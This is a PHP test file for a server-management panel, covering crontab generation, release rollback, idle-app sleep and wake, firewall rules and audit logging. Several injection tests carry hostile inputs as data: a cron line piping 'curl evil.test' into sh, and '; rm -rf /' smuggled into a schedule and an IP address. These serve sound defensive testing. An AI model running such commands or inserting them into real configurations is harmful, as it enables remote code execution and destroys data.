<?php

declare(strict_types=1);

use App\Enums\ApplicationType;
use App\Enums\DeploymentStatus;
use App\Enums\PowerState;
use App\Enums\ServerStatus;
use App\Exceptions\NoPreviousReleaseException;
use App\Exceptions\UnsafeNameException;
use App\Jobs\IdleAppSleeper;
use App\Jobs\ManageFirewallRule;
use App\Jobs\RollbackApplication;
use App\Jobs\SyncApplicationAddresses;
use App\Jobs\SyncApplicationRoute;
use App\Jobs\WakeApplication;
use App\Models\Application;
use App\Models\ApplicationMove;
use App\Models\CloudProvider;
use App\Models\Deployment;
use App\Models\Server;
use App\Services\Cloud\Tasks\CloudTask;
use App\Services\Deployment\CrontabBuilder;
use App\Services\Deployment\DeploymentCommands;
use App\Services\Process\FpmPoolBuilder;
use App\Services\Process\ProcessManager;
use App\Services\Process\SystemdUnitBuilder;
use App\Services\Runtime\AsdfManager;
use App\Services\Server\SecurityHardening;
use App\Services\SSH\SSHConnection;
use App\Services\SSH\SSHConnectionManager;
use Spatie\Activitylog\Models\Activity;
use Tests\Support\FakeSSHTransport;

function cronApp(array $attributes = []): Application
{
    return Application::factory()->create(array_merge([
        'slug' => 'my-app',
        'system_user' => 'coresmith-app-abcd',
        'type' => ApplicationType::Php,
        'php_version' => '8.5.5',
    ], $attributes));
}

function sleeperApp(array $attributes = []): Application
{
    $application = cronApp(['domain' => ($attributes['slug'] ?? 'my-app') . '.example.com', 'current_release' => '20261228120000', ...$attributes]);
    $application->server->forceFill(['status' => ServerStatus::Active])->save();

    return $application;
}

function withTransport(FakeSSHTransport $transport, callable $work): void
{
    SSHConnectionManager::createTransportUsing(fn(): FakeSSHTransport => $transport);

    try {
        $work();
    } finally {
        SSHConnectionManager::createTransportUsing(null);
    }
}

function processes(): ProcessManager
{
    $asdf = new AsdfManager;

    return new ProcessManager(new SystemdUnitBuilder($asdf), new FpmPoolBuilder($asdf));
}

test('the idle sleeper has time to rest and arm several apps over a slow link, and still finishes long before its next run', function () {
    expect((new IdleAppSleeper)->timeout)->toBe(120);
});

test('a crontab points at the current symlink so it follows deployments', function () {
    $app = cronApp(['cron_jobs' => [['schedule' => '* * * * *', 'command' => 'php artisan schedule:run']]]);
    $crontab = app(CrontabBuilder::class)->build($app);
    $scripts = implode("\n", app(CrontabBuilder::class)->scripts($app));

    expect($scripts)->toContain("-p 'WorkingDirectory=/var/coresmith/apps/my-app/current'")
        ->and($scripts)->toContain("\nphp artisan schedule:run\n")
        ->and($crontab . $scripts)->not->toContain('/releases/');
});

test('a crontab carries the resolved runtime path and logs to the scheduler log', function () {
    $app = cronApp(['cron_jobs' => [['schedule' => '* * * * *', 'command' => 'php artisan schedule:run']]]);

    expect(implode("\n", app(CrontabBuilder::class)->scripts($app)))->toContain('PATH=/opt/asdf-data/installs/php/8.5.5/bin')
        ->and(app(CrontabBuilder::class)->scripts($app)['/etc/coresmith/cron/my-app/0.sh'] ?? '')->toStartWith("exec >> '/var/coresmith/apps/my-app/shared/logs/scheduler.log' 2>&1\n");
});

test('a cron command containing a newline stays in its script and cannot add cron entries', function () {
    $app = cronApp(['cron_jobs' => [['schedule' => '* * * * *', 'command' => "ok\n* * * * * root curl evil.test|sh"]]]);
    $crontab = app(CrontabBuilder::class)->build($app);

    expect(substr_count($crontab, "\n"))->toBe(2)
        ->and($crontab)->not->toContain('evil.test')
        ->and(app(CrontabBuilder::class)->scripts($app)['/etc/coresmith/cron/my-app/0.sh'] ?? '')->toBe("exec >> '/var/coresmith/apps/my-app/shared/logs/scheduler.log' 2>&1\n{\nok\n* * * * * root curl evil.test|sh\n} < /dev/null\n");
});

test('a malformed cron schedule is refused', function () {
    $app = cronApp(['cron_jobs' => [['schedule' => '* * * * *; rm -rf /', 'command' => 'true']]]);

    app(CrontabBuilder::class)->build($app);
})->throws(UnsafeNameException::class);

test('rolling back swaps to the previous release', function () {
    $app = cronApp();
    Deployment::factory()->for($app)->create(['release' => '1', 'status' => DeploymentStatus::Succeeded]);
    $transport = (new FakeSSHTransport)->respondTo('ls -1dt', "/var/coresmith/apps/my-app/releases/2/\n/var/coresmith/apps/my-app/releases/1/\n", 0);

    withTransport($transport, function () use ($app): void {
        (new RollbackApplication($app))->handle(app(SSHConnectionManager::class), new DeploymentCommands(new AsdfManager));
    });

    $commands = implode("\n", $transport->commands());

    expect($commands)->toContain('ln -sfn /var/coresmith/apps/my-app/releases/1 /var/coresmith/apps/my-app/current.tmp')
        ->and($commands)->toContain('mv -Tf');
});

test('rolling back with only one release refuses rather than breaking the symlink', function () {
    $app = cronApp();
    $transport = (new FakeSSHTransport)->respondTo('ls -1dt', "/var/coresmith/apps/my-app/releases/1/\n", 0);

    withTransport($transport, function () use ($app): void {
        (new RollbackApplication($app))->handle(app(SSHConnectionManager::class), new DeploymentCommands(new AsdfManager));
    });
})->throws(NoPreviousReleaseException::class);

test('an app idle past its timeout is put to sleep', function () {
    $app = sleeperApp([
        'power_state' => PowerState::Active,
        'idle_timeout_minutes' => 30,
        'last_request_at' => now()->subMinutes(45),
    ]);

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Sleeping);
});

test('an idle app on a server that is moving between panels is left alone', function () {
    $app = sleeperApp([
        'power_state' => PowerState::Active,
        'idle_timeout_minutes' => 30,
        'last_request_at' => now()->subMinutes(45),
    ]);
    $app->server->forceFill(['status' => ServerStatus::Moving])->save();
    $transport = new FakeSSHTransport;

    withTransport($transport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active)
        ->and($transport->connected())->toBeFalse();
});

test('an app inside its idle window keeps running', function () {
    $app = sleeperApp([
        'power_state' => PowerState::Active,
        'idle_timeout_minutes' => 30,
        'last_request_at' => now()->subMinutes(5),
    ]);

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active);
});

test('an app with sleeping disabled never sleeps', function () {
    $app = sleeperApp([
        'power_state' => PowerState::Active,
        'idle_timeout_minutes' => 0,
        'last_request_at' => now()->subDays(30),
    ]);

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active);
});

test('a new app never sleeps on its own', function () {
    $app = sleeperApp(['power_state' => PowerState::Active, 'last_request_at' => now()->subDays(30)]);

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->idle_timeout_minutes)->toBe(0)
        ->and($app->fresh()->power_state)->toBe(PowerState::Active);
});

test('an app asleep that may not sleep is woken without waiting for a visit', function () {
    $app = sleeperApp(['power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $app->server->forceFill(['status' => ServerStatus::Active])->save();

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active);
});

test('an app asleep with a deploy or a move to another server under way is left for it to finish', function () {
    $deploying = sleeperApp(['power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $deploying->server->forceFill(['status' => ServerStatus::Active])->save();
    Deployment::factory()->create(['application_id' => $deploying->id, 'status' => DeploymentStatus::Running]);
    $moving = sleeperApp(['slug' => 'moving-app', 'system_user' => 'coresmith-app-efgh', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $moving->server->forceFill(['status' => ServerStatus::Active])->save();
    ApplicationMove::factory()->create(['application_id' => $moving->id, 'state' => ApplicationMove::DEPLOYING]);
    $transport = new FakeSSHTransport;

    withTransport($transport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect(collect([$deploying, $moving])->reject(fn(Application $app): bool => $app->fresh()->power_state === PowerState::Sleeping)->pluck('slug')->all())->toBe([])
        ->and($transport->connected())->toBeFalse();
});

test('an app asleep that may sleep waits for its next visit, and one on a server that is moving, being resized, not answering, waiting on a host key check or disconnected is left alone', function () {
    $sleepy = sleeperApp(['power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 30]);
    $sleepy->server->forceFill(['status' => ServerStatus::Active])->save();
    $moving = sleeperApp(['slug' => 'moving-app', 'system_user' => 'coresmith-app-efgh', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $moving->server->forceFill(['status' => ServerStatus::Moving])->save();
    $resized = sleeperApp(['slug' => 'resized-app', 'system_user' => 'coresmith-app-ijkl', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $server = $resized->server;
    $server->forceFill(['status' => ServerStatus::Active, 'cloud_provider_id' => CloudProvider::factory()->for($server->team)->create()->getKey(), 'provider_server_id' => '4711'])->save();
    CloudTask::start($server, CloudTask::RESIZE, 'wait_off', ['from' => 'cx22', 'to' => 'cx32', 'power_cycle' => true]);
    $offline = sleeperApp(['slug' => 'offline-app', 'system_user' => 'coresmith-app-mnop', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $offline->server->forceFill(['status' => ServerStatus::Active, 'unreachable_since' => now()->subHour()])->save();
    $checking = sleeperApp(['slug' => 'checking-app', 'system_user' => 'coresmith-app-qrst', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $checking->server->forceFill(['status' => ServerStatus::Active, 'pending_host_key_fingerprint' => 'SHA256:NewNewNewNewNewNewNewNewNewNewNewNewNewNewNew'])->save();
    $disconnected = sleeperApp(['slug' => 'disconnected-app', 'system_user' => 'coresmith-app-uvwx', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $disconnected->server->forceFill(['status' => ServerStatus::Disconnected])->save();
    $transport = new FakeSSHTransport;

    withTransport($transport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect(collect([$sleepy, $moving, $resized, $offline, $checking, $disconnected])->reject(fn(Application $app): bool => $app->fresh()->power_state === PowerState::Sleeping)->pluck('slug')->all())->toBe([])
        ->and($transport->connected())->toBeFalse();
});

test('waking a sleeping app starts it', function () {
    $app = sleeperApp(['power_state' => PowerState::Sleeping]);

    withTransport(new FakeSSHTransport, function () use ($app): void {
        (new WakeApplication($app))->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active);
});

test('waking a stopped app does nothing, since stopping was deliberate', function () {
    $app = sleeperApp(['power_state' => PowerState::Stopped]);
    $transport = new FakeSSHTransport;

    withTransport($transport, function () use ($app): void {
        (new WakeApplication($app))->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Stopped)
        ->and($transport->commands())->toBe([]);
});

test('a user firewall rule is applied and logged', function () {
    $server = Server::factory()->create(['host_key_fingerprint' => null, 'os_name' => 'ubuntu']);
    $transport = new FakeSSHTransport;

    withTransport($transport, function () use ($server): void {
        (new ManageFirewallRule($server, 'allow', 6379, '203.0.113.5'))->handle(app(SSHConnectionManager::class));
    });

    expect(implode("\n", $transport->commands()))->toContain('ufw allow from 203.0.113.5 to any port 6379')
        ->and(Activity::where('description', 'firewall_rule_changed')->count())->toBe(1);
});

test('a firewall rule with a bad address never reaches the server', function () {
    $server = Server::factory()->create(['host_key_fingerprint' => null, 'os_name' => 'ubuntu']);
    $transport = new FakeSSHTransport;

    withTransport($transport, function () use ($server): void {
        (new ManageFirewallRule($server, 'allow', 6379, '1.2.3.4; rm -rf /'))->handle(app(SSHConnectionManager::class));
    });
})->throws(InvalidArgumentException::class);

test('auditd is installed only when the server opts in', function () {
    $server = Server::factory()->create(['host_key_fingerprint' => null, 'os_name' => 'ubuntu', 'audit_logging_enabled' => true]);
    $transport = new FakeSSHTransport;
    $connection = (new SSHConnection($server, $transport))->connect();

    (new SecurityHardening)->harden($connection);

    expect(implode("\n", $transport->commands()))->toContain('auditctl')
        ->and($transport->uploads())->toHaveKey('/etc/audit/rules.d/coresmith.rules');
});

test('auditd is skipped when the server has not opted in', function () {
    $server = Server::factory()->create(['host_key_fingerprint' => null, 'os_name' => 'ubuntu', 'audit_logging_enabled' => false]);
    $transport = new FakeSSHTransport;
    $connection = (new SSHConnection($server, $transport))->connect();

    (new SecurityHardening)->harden($connection);

    expect($transport->uploads())->not->toHaveKey('/etc/audit/rules.d/coresmith.rules');
});

test('the cron files and the scripts they run are audited alongside the crontabs', function (string $rule) {
    expect((new SecurityHardening)->auditRules())->toContain("\n{$rule}\n");
})->with([
    '-w /etc/crontab -p wa -k crontab',
    '-w /etc/cron.d/ -p wa -k crontab',
    '-w /etc/coresmith/cron/ -p wa -k crontab',
    '-w /var/spool/cron/ -p wa -k crontab',
]);

test('the audit rules watch every sensitive path from the spec', function (string $path) {
    expect((new SecurityHardening)->auditRules())->toContain($path);
})->with(['/etc/sudoers', '/etc/ssh/sshd_config', '/etc/shadow', '/etc/coresmith/', '/etc/crontab']);

test('idle apps on a server being resized are left alone', function () {
    $app = sleeperApp(['idle_timeout_minutes' => 15, 'last_request_at' => now()->subMinutes(20), 'power_state' => PowerState::Active]);
    $other = sleeperApp(['slug' => 'other-app', 'system_user' => 'coresmith-app-efgh', 'idle_timeout_minutes' => 15, 'last_request_at' => now()->subMinutes(20), 'power_state' => PowerState::Active]);
    $server = $app->server;
    $server->forceFill(['cloud_provider_id' => CloudProvider::factory()->for($server->team)->create()->getKey(), 'provider_server_id' => '4711'])->save();
    CloudTask::start($server, CloudTask::RESIZE, 'wait_off', ['from' => 'cx22', 'to' => 'cx32', 'power_cycle' => true]);
    $transport = new FakeSSHTransport;

    withTransport($transport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active)
        ->and($other->fresh()->power_state)->toBe(PowerState::Sleeping)
        ->and(collect($transport->commands())->filter(fn(string $command): bool => str_contains($command, 'coresmith-app-my-app'))->all())->toBe([]);
});

test('an app put to sleep and woken again gets its route rebuilt each time, so visitors see the starting page and then the app', function () {
    Queue::fake();
    $app = sleeperApp(['power_state' => PowerState::Active, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subMinutes(45)]);

    withTransport(new FakeSSHTransport, function () use ($app): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
        Queue::assertPushed(SyncApplicationRoute::class, 1);
        (new WakeApplication($app->fresh()))->handle(app(SSHConnectionManager::class), processes());
    });

    Queue::assertPushed(SyncApplicationRoute::class, 2);
});

test('an app reached at its tailnet or preview address gets those rebuilt when it sleeps and wakes, and an app without one gets no address work', function () {
    Queue::fake();
    $app = sleeperApp(['power_state' => PowerState::Active, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subMinutes(45), 'tailnet' => true]);
    sleeperApp(['slug' => 'plain-app', 'system_user' => 'coresmith-app-efgh', 'power_state' => PowerState::Active, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subMinutes(45)]);

    withTransport(new FakeSSHTransport, function () use ($app): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
        Queue::assertPushed(SyncApplicationAddresses::class, 1);
        (new WakeApplication($app->fresh()))->handle(app(SSHConnectionManager::class), processes());
    });

    Queue::assertPushed(SyncApplicationAddresses::class, 2);
    Queue::assertNotPushed(SyncApplicationAddresses::class, fn(SyncApplicationAddresses $job): bool => !$job->application->is($app));
});

test('an idle app is left awake while it deploys or moves, and for its idle window after a deploy finishes', function () {
    $idle = ['power_state' => PowerState::Active, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subMinutes(45)];
    $deploying = sleeperApp($idle);
    Deployment::factory()->create(['application_id' => $deploying->id, 'status' => DeploymentStatus::Running, 'finished_at' => null]);
    $deployed = sleeperApp(['slug' => 'deployed-app', 'system_user' => 'coresmith-app-efgh', ...$idle]);
    Deployment::factory()->succeeded()->create(['application_id' => $deployed->id, 'started_at' => now()->subMinutes(12), 'finished_at' => now()->subMinutes(10)]);
    $moving = sleeperApp(['slug' => 'moving-app', 'system_user' => 'coresmith-app-ijkl', ...$idle]);
    ApplicationMove::factory()->create(['application_id' => $moving->id, 'state' => ApplicationMove::DEPLOYING]);
    $stale = sleeperApp(['slug' => 'stale-app', 'system_user' => 'coresmith-app-mnop', ...$idle]);
    Deployment::factory()->succeeded()->create(['application_id' => $stale->id, 'started_at' => now()->subMinutes(42), 'finished_at' => now()->subMinutes(40)]);

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect(collect([$deploying, $deployed, $moving, $stale])->mapWithKeys(fn(Application $app): array => [$app->slug => $app->fresh()->power_state])->all())
        ->toBe(['my-app' => PowerState::Active, 'deployed-app' => PowerState::Active, 'moving-app' => PowerState::Active, 'stale-app' => PowerState::Sleeping]);
});

test('an app that no longer offers Sleep when idle is never put to sleep, even with its old timeout', function (array $attributes) {
    $app = sleeperApp(['power_state' => PowerState::Active, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subMinutes(45), ...$attributes]);

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active);
})->with([
    'a static site' => [['type' => ApplicationType::Static, 'php_version' => null]],
    'an encore app' => [['type' => ApplicationType::Go, 'framework' => 'encore', 'php_version' => null]],
]);

test('an app asleep that no longer offers Sleep when idle is woken, even with its old timeout', function (array $attributes) {
    $app = sleeperApp(['power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 30, ...$attributes]);
    $app->server->forceFill(['status' => ServerStatus::Active])->save();

    withTransport(new FakeSSHTransport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active);
})->with([
    'a static site' => [['type' => ApplicationType::Static, 'php_version' => null]],
    'an encore app' => [['type' => ApplicationType::Go, 'framework' => 'encore', 'php_version' => null]],
]);

test('an app that fails to stop is reported and skipped, so the other idle apps still sleep and asleep ones still wake', function () {
    $idle = ['power_state' => PowerState::Active, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subMinutes(45), 'current_release' => '20261228120000'];
    $failing = sleeperApp($idle);
    $sleepy = sleeperApp(['slug' => 'sleepy-app', 'system_user' => 'coresmith-app-efgh', ...$idle]);
    $resting = sleeperApp(['slug' => 'resting-app', 'system_user' => 'coresmith-app-ijkl', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 0]);
    $resting->server->forceFill(['status' => ServerStatus::Active])->save();
    $transport = (new FakeSSHTransport)->respondTo("systemctl stop 'coresmith-app-my-app-fpm'", 'Unit coresmith-app-my-app-fpm.service not loaded.', 5);

    withTransport($transport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect([$failing->fresh()->power_state, $sleepy->fresh()->power_state, $resting->fresh()->power_state])->toBe([PowerState::Active, PowerState::Sleeping, PowerState::Active]);
});

test('an app that never deployed, or whose server is not answering, is not put to sleep', function () {
    $idle = ['power_state' => PowerState::Active, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subMinutes(45)];
    $new = sleeperApp(['current_release' => null, ...$idle]);
    $unreachable = sleeperApp(['slug' => 'far-app', 'system_user' => 'coresmith-app-efgh', 'current_release' => '20261228120000', ...$idle]);
    $unreachable->server->forceFill(['unreachable_since' => now()->subMinutes(10)])->save();
    $transport = new FakeSSHTransport;

    withTransport($transport, function (): void {
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect([$new->fresh()->power_state, $unreachable->fresh()->power_state])->toBe([PowerState::Active, PowerState::Active])
        ->and($transport->connected())->toBeFalse();
});

test('starting an app starts its idle clock again, so it is not put straight back to sleep', function () {
    $app = sleeperApp(['power_state' => PowerState::Stopped, 'idle_timeout_minutes' => 30, 'last_request_at' => now()->subDay(), 'current_release' => '20261228120000']);

    withTransport(new FakeSSHTransport, function () use ($app): void {
        $connection = app(SSHConnectionManager::class)->for($app->server);
        processes()->start($connection, $app);
        (new IdleAppSleeper)->handle(app(SSHConnectionManager::class), processes());
    });

    expect($app->fresh()->power_state)->toBe(PowerState::Active)
        ->and($app->fresh()->last_request_at?->diffInSeconds(now(), true))->toBeLessThan(5);
});

test('a visit to a sleeping app that is deploying or moving waits for that to finish, so the deploy starts the new release itself', function () {
    $deploying = sleeperApp(['power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 30]);
    Deployment::factory()->create(['application_id' => $deploying->id, 'status' => DeploymentStatus::Running]);
    $moving = sleeperApp(['slug' => 'moving-app', 'system_user' => 'coresmith-app-efgh', 'power_state' => PowerState::Sleeping, 'idle_timeout_minutes' => 30]);
    ApplicationMove::factory()->create(['application_id' => $moving->id, 'state' => ApplicationMove::DEPLOYING]);
    $transport = new FakeSSHTransport;

    withTransport($transport, function () use ($deploying, $moving): void {
        (new WakeApplication($deploying))->handle(app(SSHConnectionManager::class), processes());
        (new WakeApplication($moving))->handle(app(SSHConnectionManager::class), processes());
    });

    expect([$deploying->fresh()->power_state, $moving->fresh()->power_state])->toBe([PowerState::Sleeping, PowerState::Sleeping])
        ->and($transport->connected())->toBeFalse();
});

test("waking an app waits up to 20 seconds for its web process to answer before visitors are sent to it, and an app without one doesn't wait", function () {
    $web = sleeperApp(['type' => ApplicationType::Js, 'framework' => 'sveltekit', 'js_runtime' => 'node', 'node_version' => '24.1.0', 'php_version' => null, 'base_port' => 8090, 'power_state' => PowerState::Sleeping]);
    $fpm = sleeperApp(['slug' => 'fpm-app', 'system_user' => 'coresmith-app-efgh', 'base_port' => 8100, 'power_state' => PowerState::Sleeping]);
    $transport = new FakeSSHTransport;

    withTransport($transport, function () use ($web, $fpm): void {
        (new WakeApplication($web))->handle(app(SSHConnectionManager::class), processes());
        (new WakeApplication($fpm))->handle(app(SSHConnectionManager::class), processes());
    });

    $waits = collect($transport->commands())->filter(fn(string $command): bool => str_contains($command, '/dev/tcp/127.0.0.1/'))->values();

    expect($waits)->toHaveCount(1)
        ->and($waits[0])->toContain('/dev/tcp/127.0.0.1/8090')
        ->and($waits[0])->toStartWith('timeout 20 ');
});
